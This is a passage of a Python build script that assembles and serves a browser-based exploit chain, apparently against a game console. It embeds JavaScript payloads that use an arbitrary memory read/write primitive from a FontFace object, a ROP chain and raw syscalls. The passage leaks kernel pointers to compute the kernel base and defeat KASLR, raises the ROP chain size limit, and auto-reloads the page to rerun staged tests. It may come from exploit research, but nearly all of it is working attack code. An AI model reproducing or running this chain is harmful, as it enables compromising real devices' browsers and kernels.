        if (meta.ipmi_out) ipmi_buf('IPMI_OUT', meta.ipmi_out);
      }
      flush_beacons();

      // generic named-probe returns + buffers (AGGR_PROBE)
      if (meta.probe_groups && meta.probe_groups.length) {
        for (let gi = 0; gi < meta.probe_groups.length; gi++) {
          const grp = meta.probe_groups[gi];
          for (let pi = 0; pi < grp.count; pi++) {
            const pidx = grp.start + pi;
            const plo = stage_view.getUint32(RESULT_OFF + pidx * 8, true);
            const phi = stage_view.getUint32(RESULT_OFF + pidx * 8 + 4, true);
            let pv = plo + phi * 4294967296;
            if (phi >= 0x80000000) pv = pv - 18446744073709551616;
            beacon('PROBE_CALL', 'group=' + grp.name + '|i=' + pi + '|slot=' + pidx + '|ret=' + pv + '|hex=0x' + hex32(phi) + hex32(plo));
          }
        }
      } else if (meta.probe_count) {
        for (let pi = 0; pi < meta.probe_count; pi++) {
          const pidx = meta.probe_start + pi;
          const plo = stage_view.getUint32(RESULT_OFF + pidx * 8, true);
          const phi = stage_view.getUint32(RESULT_OFF + pidx * 8 + 4, true);
          let pv = plo + phi * 4294967296;
          if (phi >= 0x80000000) pv = pv - 18446744073709551616;
          beacon('PROBE_CALL', 'i=' + pi + '|slot=' + pidx + '|ret=' + pv + '|hex=0x' + hex32(phi) + hex32(plo));
        }
      }
      flush_beacons();
      if (meta.probe_bufs) {
        for (const pname in meta.probe_bufs) {
          try {
            const pspec = meta.probe_bufs[pname];
            const psz = Math.min(pspec.size || 0x20, 0x40);
            const po = stage_offset(pspec.ptr, psz);
            let phex = '';
            for (let pb = 0; pb < psz; pb++) phex += ('0' + stage_view.getUint8(po + pb).toString(16)).slice(-2);
            const pu0 = stage_view.getUint32(po, true);
            beacon('PROBE_BUF', 'name=' + pname + '|u0=0x' + pu0.toString(16) + '|hex=' + phex);
            flush_beacons();
          } catch (probe_buf_err) {
            beacon('PROBE_BUF', 'name=' + pname + '|err=' + String((probe_buf_err && probe_buf_err.message) || probe_buf_err).slice(0, 40));
          }
        }
      }
      flush_beacons();

      // tail slots (IPv6 / pipe / socketpair / mmap / sysctl / thr_self / aio_init / notify)
      if (meta.tail_start) {
        for (let i = meta.tail_start; i < poc_calls; i++) {
          const lo = stage_view.getUint32(RESULT_OFF + i * 8, true);
          const hi = stage_view.getUint32(RESULT_OFF + i * 8 + 4, true);
          let v = lo + hi * 4294967296;
          if (hi >= 0x80000000) v = v - 18446744073709551616;
          beacon('POC_T' + i, 'hex=0x' + hex32(hi) + hex32(lo) + '|sval=' + v);
        }
      }
      flush_beacons();

      // IPv6 RTHDR round-trip readback
      if (meta.rthdr_buf) {
        try {
          const ro = stage_offset(meta.rthdr_buf, meta.rthdr_len);
          let hdr = '';
          for (let b = 0; b < 8; b++) hdr += ('0' + stage_view.getUint8(ro + b).toString(16)).slice(-2);
          let pat_ok = true;
          for (let k = 4; k < meta.rthdr_len; k++) {
            if (stage_view.getUint8(ro + k) !== ((k * 7 + 0x41) & 0xff)) { pat_ok = false; break; }
          }
          beacon('RTHDR', 'hdr=' + hdr + '|pattern=' + (pat_ok ? 'ok' : 'mismatch'));
        } catch (rthdr_err) {
          beacon('RTHDR', 'err=' + String((rthdr_err && rthdr_err.message) || rthdr_err).slice(0, 40));
        }
      }

      // pipe / socketpair fds
      if (meta.pipefds) {
        try {
          const po = stage_offset(meta.pipefds, 8);
          beacon('PIPE', 'r=' + stage_view.getInt32(po, true) + '|w=' + stage_view.getInt32(po + 4, true));
        } catch (pipe_err) {}
      }
      if (meta.spfds) {
        try {
          const so = stage_offset(meta.spfds, 8);
          beacon('SOCKPAIR', 'a=' + stage_view.getInt32(so, true) + '|b=' + stage_view.getInt32(so + 4, true));
        } catch (sp_err) {}
      }

      // sysctl(kern.version) output
      if (meta.scbuf) {
        try {
          const bo = stage_offset(meta.scbuf, 48);
          let txt = '';
          for (let b = 0; b < 48; b++) {
            const c = stage_view.getUint8(bo + b);
            txt += (c >= 32 && c < 127) ? String.fromCharCode(c) : '.';
          }
          beacon('SYSCTL', 'str=' + txt);
          const lo = stage_view.getUint32(stage_offset(meta.sclen, 8), true);
          beacon('SYSCTL', 'len=' + lo);
        } catch (sc_err) {
          beacon('SYSCTL', 'err=' + String((sc_err && sc_err.message) || sc_err).slice(0, 40));
        }
      }

      // thr_self tid
      if (meta.tid) {
        try {
          const to = stage_offset(meta.tid, 8);
          beacon('THR_SELF', 'tid=' + stage_view.getUint32(to, true));
        } catch (tid_err) {}
      }
      flush_beacons();

      // KASLR reply scan (proven 0x1f0/0x41 layout; reads occupy slots 7..14)
      if (meta.reply) {
        try {
          const reply_addr = meta.reply;
          let reply_len = 0;
          let reply_slot = -1;
          for (let li = 14; li >= 7; li--) {
            const llo = stage_view.getUint32(RESULT_OFF + li * 8, true);
            const lhi = stage_view.getUint32(RESULT_OFF + li * 8 + 4, true);
            let lv = llo + lhi * 4294967296;
            if (lhi >= 0x80000000) lv = lv - 18446744073709551616;
            if (lv > 0 && lv <= 0x1000) { reply_len = lv; reply_slot = li; break; }
          }
          beacon('KR_REPLY', 'slot=' + reply_slot + '|len=' + reply_len);
          if (reply_len > 0) {
            const ro = stage_offset(reply_addr, reply_len);
            const rtype = stage_view.getUint8(ro + 3);
            const raddrs = stage_view.getUint32(ro + 12, true);
            const rseq = stage_view.getUint32(ro + 20, true);
            const rerrno = stage_view.getInt32(ro + 24, true);
            beacon('KR_HDR', 'type=' + rtype + '|addrs=0x' + raddrs.toString(16) + '|seq=0x' + rseq.toString(16) + '|errno=' + rerrno);

            for (let ho = 0; ho < 0x1e0 && ho + 0x20 <= reply_len; ho += 0x20) {
              let hexrow = '';
              for (let b = 0; b < 0x20; b++) hexrow += ('0' + stage_view.getUint8(ro + ho + b).toString(16)).slice(-2);
              beacon('KR_HEX', '@' + ho.toString(16).padStart(3, '0') + '=' + hexrow);
            }

            const sites = [0x110, 0x138, 0x170, 0x180];
            for (let s = 0; s < sites.length; s++) {
              const so = sites[s];
              if (so + 8 > reply_len) continue;
              const lo = stage_view.getUint32(ro + so, true);
              const hi = stage_view.getUint32(ro + so + 4, true);
              const ptr = (BigInt(hi) << 32n) | BigInt(lo);
              beacon('KR_KPTR', '@0x' + so.toString(16) + '=0x' + ptr.toString(16));
            }

            if (reply_len >= 0x178) {
              const glo = stage_view.getUint32(ro + 0x170, true);
              const ghi = stage_view.getUint32(ro + 0x174, true);
              const leaked = (BigInt(ghi) << 32n) | BigInt(glo);
              if (ghi >= 0xffffff80) {
                const guard_unslid = 0xffffffff83b5c310n;
                const text_base = 0xffffffff80210000n;
                const kbase = text_base + (leaked - guard_unslid);
                beacon('KR_KBASE', 'guard=0x' + leaked.toString(16) + '|kbase=0x' + kbase.toString(16) + '|64k=' + ((kbase & 0xffffn) === 0n));
              } else {
                beacon('KR_KBASE', 'guard_bad=0x' + leaked.toString(16));
              }
            } else {
              beacon('KR_KBASE', 'reply_too_short');
            }
          }
        } catch (kaslr_err) {
          beacon('KR_ERR', String((kaslr_err && kaslr_err.message) || kaslr_err).slice(0, 60));
        }
      }
      flush_beacons();
    } catch (dump_error) {
      beacon('POC_DUMP', 'err=' + String((dump_error && dump_error.message) || dump_error).slice(0, 80));
      flush_beacons();
    }

    graph_snapshot = null;"""


PROBES_JS_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "probes.js")


def inject_probes(body):
    """Inject the probes.js registry and a guarded AGGR_PROBE dispatcher.

    Purely additive: when AGGR_PROBE is empty the dispatcher is inert and the
    payload behaves exactly as before. Only applied to the aggressive phase.
    """
    probe_name = os.environ.get("AGGR_PROBE", "").strip()
    probe_spec = os.environ.get("AGGR_PROBE_SPEC", "").strip()
    with open(PROBES_JS_PATH, "r", encoding="utf-8") as fh:
        probes_js = fh.read()

    anchor_run = "function poc_run() {"
    if body.count(anchor_run) != 1:
        raise SystemExit("probes: poc_run anchor count != 1 (got %d)" % body.count(anchor_run))
    body = body.replace(anchor_run, probes_js + "\n\n" + anchor_run, 1)

    dispatch = (
        "\n  // ---------- generic named probe (AGGR_PROBE) ----------\n"
        "  var AGGR_PROBE = " + json.dumps(probe_name) + ";\n"
        "  var AGGR_PROBE_SPEC = " + json.dumps(probe_spec) + ";\n"
        "  beacon('PROBE_SELECT', 'name=' + AGGR_PROBE + '|have=' +\n"
        "    (typeof AGGR_PROBES !== 'undefined' && !!AGGR_PROBES[AGGR_PROBE]));\n"
        "  if (AGGR_PROBE && typeof AGGR_PROBES !== 'undefined' && AGGR_PROBES[AGGR_PROBE]) {\n"
        "    var _probe_spec = null;\n"
        "    try { _probe_spec = AGGR_PROBE_SPEC ? JSON.parse(AGGR_PROBE_SPEC) : null; } catch (_probe_spec_err) { _probe_spec = null; }\n"
        "    beacon('PROBE_ENTER', 'name=' + AGGR_PROBE + '|spec=' + (AGGR_PROBE_SPEC || '{}'));\n"
        "    AGGR_PROBES[AGGR_PROBE]({\n"
        "      malloc: malloc, write8: write8, write16: write16, write32: write32, write64: write64,\n"
        "      write_string: write_string,\n"
        "      zero: function (p, n) { for (var zi = 0; zi < n; zi++) write8(p + zi, 0); },\n"
        "      push: push, syscall: poc_syscall, meta: meta, spec: _probe_spec,\n"
        "      callsLen: function () { return calls.length; }\n"
        "    });\n"
        "  }\n"
    )
    anchor_ret = "  return calls;\n}"
    if body.count(anchor_ret) != 1:
        raise SystemExit("probes: return-calls anchor count != 1 in aggressive payload (got %d)" % body.count(anchor_ret))
    body = body.replace(anchor_ret, dispatch + anchor_ret, 1)
    return body


# Files that build() regenerates (patched) every run. They are excluded from the
# generic tree sync so stale patches never accumulate; build() rewrites them
# from the pristine GAL source + the current environment instead.
_PATCHED_REL = {
    os.path.normpath(os.path.join("src", "native", "rop.js")),
    os.path.normpath(os.path.join("src", "native", "boot.js")),
    os.path.normpath(os.path.join("src", "core.js")),
    os.path.normpath(os.path.join("src", "poc", "payload.js")),
}


def _replace_with_retry(tmp, path, attempts=25, delay=0.2):
    """os.replace with retries for the served docroot.

    The console can be reading the target file at the exact moment of the
    swap; on Windows the rename then fails with PermissionError even though
    the reader closes milliseconds later. Retrying rides out that window
    instead of aborting the whole probe run.
    """
    for i in range(attempts):
        try:
            os.replace(tmp, path)
            return
        except PermissionError:
            if i == attempts - 1:
                raise
            time.sleep(delay)


def _atomic_write_text(path, text):
    """Write text atomically (fully-written temp file then os.replace).

    The console can fetch any served file at any moment (it auto-reloads every
    few seconds). A plain open('w') truncates the target before writing, so a
    fetch in that window can read a partial file or get a 404, which kills the
    page. os.replace swaps the finished file in one step.
    """
    directory = os.path.dirname(path) or "."
    os.makedirs(directory, exist_ok=True)
    fd, tmp = tempfile.mkstemp(dir=directory, prefix=".tmp-", suffix=".part")
    try:
        with os.fdopen(fd, "w", encoding="utf-8", newline="") as fh:
            fh.write(text)
        _replace_with_retry(tmp, path)
    finally:
        if os.path.exists(tmp):
            try:
                os.remove(tmp)
            except OSError:
                pass


def _atomic_copy(src, dst):
    directory = os.path.dirname(dst) or "."
    os.makedirs(directory, exist_ok=True)
    fd, tmp = tempfile.mkstemp(dir=directory, prefix=".tmp-", suffix=".part")
    try:
        with os.fdopen(fd, "wb") as fh, open(src, "rb") as rf:
            shutil.copyfileobj(rf, fh)
        shutil.copystat(src, tmp)
        _replace_with_retry(tmp, dst)
    finally:
        if os.path.exists(tmp):
            try:
                os.remove(tmp)
            except OSError:
                pass


def _sync_tree(src, dst):
    """Refresh dst from src WITHOUT ever deleting dst.

    Adds missing files and replaces ones whose size differs from src, each via
    an atomic swap, so the served tree is never momentarily incomplete. Patched
    files are only seeded if absent (build() overwrites them next).
    """
    for root, _dirs, files in os.walk(src):
        rel = os.path.relpath(root, src)
        tgt = dst if rel == "." else os.path.join(dst, rel)
        os.makedirs(tgt, exist_ok=True)
        for name in files:
            relf = name if rel == "." else os.path.join(rel, name)
            patched = os.path.normpath(relf) in _PATCHED_REL
            s = os.path.join(root, name)
            d = os.path.join(tgt, name)
            if os.path.exists(d):
                if patched:
                    continue
                try:
                    if os.path.getsize(d) == os.path.getsize(s):
                        continue
                except OSError:
                    pass
            _atomic_copy(s, d)


def build():
    # Never delete the served tree. The console auto-reloads every few seconds
    # and may fetch any file at any moment, so the old rmtree+copytree left a
    # window where /src/native/rop.js 404'd and the page died for good. Instead
    # refresh files in place (atomically) and rebuild the patched files from
    # pristine GAL below, so repeated builds never stack patches.
    _sync_tree(GAL, DST)

    for extra in ("krecon.js", "kprobe.js"):
        src = os.path.join(RES, "native", extra)
        if os.path.exists(src):
            _atomic_copy(src, os.path.join(SRC_DST, "native", extra))

    # Risky builds (reclaim/IPMI) can exceed the conservative ROP chain budget.
    # Raise the limit in the SERVED copy only (baseline untouched). Stage has room
    # up to RESULT_OFF (0xc000) from ROP_H (0x4000).
    rop_path = os.path.join(SRC_DST, "native", "rop.js")
    with open(os.path.join(GAL, "src", "native", "rop.js"), "r", encoding="utf-8") as fh:
        rop = fh.read()
    rop = rop.replace("const ROP_LIMIT = ROP_H + 0x1800;", "const ROP_LIMIT = ROP_H + 0x7C00;")
    _atomic_write_text(rop_path, rop)

    payloads = {"probe": PROBE_PAYLOAD, "kaslr": KASLR_PAYLOAD, "dmem": DMEM_PAYLOAD, "aggressive": AGGRESSIVE_PAYLOAD}
    if PHASE not in payloads:
        raise SystemExit("unknown PHASE: " + PHASE)
    aggr_skip = os.environ.get("AGGR_SKIP", "")
    body = payloads[PHASE].replace("__AGGR_SKIP__", aggr_skip)
    if PHASE == "aggressive":
        body = inject_probes(body)
    _atomic_write_text(os.path.join(SRC_DST, "poc", "payload.js"), body)

    if PHASE == "dmem":
        hook = DMEM_HOOK_NEW
    elif PHASE == "aggressive":
        hook = AGGRESSIVE_HOOK_NEW
    else:
        hook = KASLR_HOOK_NEW
    boot_path = os.path.join(SRC_DST, "native", "boot.js")
    with open(os.path.join(GAL, "src", "native", "boot.js"), "r", encoding="utf-8") as fh:
        boot = fh.read()

    # Diagnostic flush checkpoints (applied only to this served copy, never to
    # the proven baseline). beacons are buffered and normally flush only after
    # the pivot, so a hard block inside the pass-2 ROP chain leaves the log
    # silent with no clue where it died. These force the buffer out at each
    # native-stage step so the next boot localises the stall precisely.
    flush_points = [
        ("    await load_script(`src/poc/payload.js?v=${Date.now()}`);",
         "    await load_script(`src/poc/payload.js?v=${Date.now()}`);\n    flush_beacons();"),
        ("    const module = read_client_module();",
         "    const module = read_client_module();\n    flush_beacons();"),
        ("    const font_binary = atob(STAGE_FONT_B64);",
         "    flush_beacons();\n\n    const font_binary = atob(STAGE_FONT_B64);"),
        ("    const seen = read_uint32(read_memory(stage.backing + STAGE_NONCE, 4, 'STAGE_ALIAS'), 0);",
         "    flush_beacons();\n\n    const seen = read_uint32(read_memory(stage.backing + STAGE_NONCE, 4, 'STAGE_ALIAS'), 0);"),
        ("    const targets = resolve_kernel(module);",
         "    const targets = resolve_kernel(module);\n    flush_beacons();"),
        ("      target.sizeAdjust = next_size_adjust();",
         "      flush_beacons();\n      target.sizeAdjust = next_size_adjust();"),
        ("      beacon('SETTER_RETURN', 'pass=' + pass + '|returned=1');",
         "      beacon('SETTER_RETURN', 'pass=' + pass + '|returned=1');\n      flush_beacons();"),
        ("    beacon('PIVOT_POST', 'pivot=0x' + hex64(c1) + '|result=0x' + hex32(pivot_result_lo) + hex32(pivot_result_hi) + '|delta=' + (c1 - c0));",
         "    beacon('PIVOT_POST', 'pivot=0x' + hex64(c1) + '|result=0x' + hex32(pivot_result_lo) + hex32(pivot_result_hi) + '|delta=' + (c1 - c0));\n    flush_beacons();"),
    ]
    for anchor, replacement in flush_points:
        if anchor not in boot:
            raise SystemExit("boot.js flush anchor not found: " + anchor[:60])
        boot = boot.replace(anchor, replacement, 1)

    # Finer instrumentation: prove entry into the native stage, then flush
    # between every ARW read in read_client_module. If the web process dies or
    # hard-blocks inside one of those reads, the last beacon names the step.
    native_anchor = "  assert_handoff(handoff);\n  arw_handoff = handoff;"
    native_repl = (
        "  assert_handoff(handoff);\n"
        "  beacon('NATIVE_ENTER', 'face=0x' + hex64(handoff.weak_face) + '|backing=0x' + hex64(handoff.backing));\n"
        "  flush_beacons();\n"
        "  arw_handoff = handoff;"
    )
    if native_anchor not in boot:
        raise SystemExit("boot.js NATIVE_ENTER anchor not found")
    boot = boot.replace(native_anchor, native_repl, 1)

    reader_old = """function read_client_module() {
  const client_bytes = read_memory(arw_handoff.weak_face, 32, 'FONTFACE_CLIENT32');
  const client_address_point = read_qword(client_bytes, 0);
  const read_backing = read_qword(client_bytes, 16);
  const read_promise = read_qword(client_bytes, 24);
  const module = client_address_point - impl.wk_client_ap;
  if (!is_module_base(module) || read_backing !== arw_handoff.backing || read_promise !== arw_handoff.loaded_promise)
    throw new Error('FONTFACE_CLIENT_SHAPE');
  return module;
}"""
    reader_new = """function read_client_module() {
  beacon('READER_IN', 'face=0x' + hex64(arw_handoff.weak_face) + '|backing=0x' + hex64(arw_handoff.backing));
  flush_beacons();
  const client_bytes = read_memory(arw_handoff.weak_face, 32, 'FONTFACE_CLIENT32');
  beacon('READER_BYTES', 'len=' + client_bytes.length);
  flush_beacons();
  const client_address_point = read_qword(client_bytes, 0);
  const read_backing = read_qword(client_bytes, 16);
  const read_promise = read_qword(client_bytes, 24);
  beacon('READER_FIELDS', 'ap=0x' + hex64(client_address_point) + '|backing=0x' + hex64(read_backing) + '|promise=0x' + hex64(read_promise));
  flush_beacons();
  const module = client_address_point - impl.wk_client_ap;
  beacon('READER_MODULE', 'module=0x' + hex64(module));
  flush_beacons();
  if (!is_module_base(module) || read_backing !== arw_handoff.backing || read_promise !== arw_handoff.loaded_promise)
    throw new Error('FONTFACE_CLIENT_SHAPE');
  return module;
}"""
    if reader_old not in boot:
        raise SystemExit("boot.js read_client_module anchor not found")
    boot = boot.replace(reader_old, reader_new, 1)

    if DUMP_HOOK_OLD not in boot:
        raise SystemExit("boot.js dump anchor not found")
    boot = boot.replace(DUMP_HOOK_OLD, hook, 1)
    _atomic_write_text(boot_path, boot)

    # Optional auto-reload: after every verdict the served page reloads itself,
    # so the next staged test runs without any user action. A run that hangs
    # (JS blocked in the ROP chain) cannot reload - the user then reopens the
    # Guide once and the next staged test runs. The orchestrator turns this off
    # for the final census build.
    if os.environ.get("AGGR_AUTORELOAD", "0") == "1":
        core_path = os.path.join(SRC_DST, "core.js")
        with open(os.path.join(GAL, "src", "core.js"), "r", encoding="utf-8") as fh:
            core = fh.read()
        anchor = "  resolve_userland({ ok, verdict: value });"
        if anchor not in core:
            raise SystemExit("core.js settle anchor not found")
        # Use a repeating reload, not a one-shot timer: if the single timer is
        # lost (e.g. an exception after resolve_userland) the page retries every
        # interval until it navigates. A still-alive page therefore keeps
        # re-testing the staged build with no user action; a hard hang still
        # needs a reopen. AGGR_RELOAD_MS tunes the inter-run dead time (floor
        # 2500ms so verdict/beacon posts are not truncated by a reload).
        try:
            reload_ms = int(os.environ.get("AGGR_RELOAD_MS", "8000") or "8000")
        except ValueError:
            reload_ms = 8000
        if reload_ms < 2500:
            reload_ms = 2500
        core = core.replace(
            anchor,
            anchor + "\n  try { setInterval(function () { location.reload(); }, %d); } catch (reload_error) {}" % reload_ms,
            1,
        )
        _atomic_write_text(core_path, core)
        print("auto-reload: on")

    main = open(os.path.join(SRC_DST, "main.js"), encoding="utf-8").read()
    print("built phase=%s -> %s" % (PHASE, DST))
    print("main.js preloads/loads krecon:", "krecon" in main)
    print("kernel.js present:", os.path.exists(os.path.join(SRC_DST, "native", "kernel.js")))


if __name__ == "__main__":
    build()




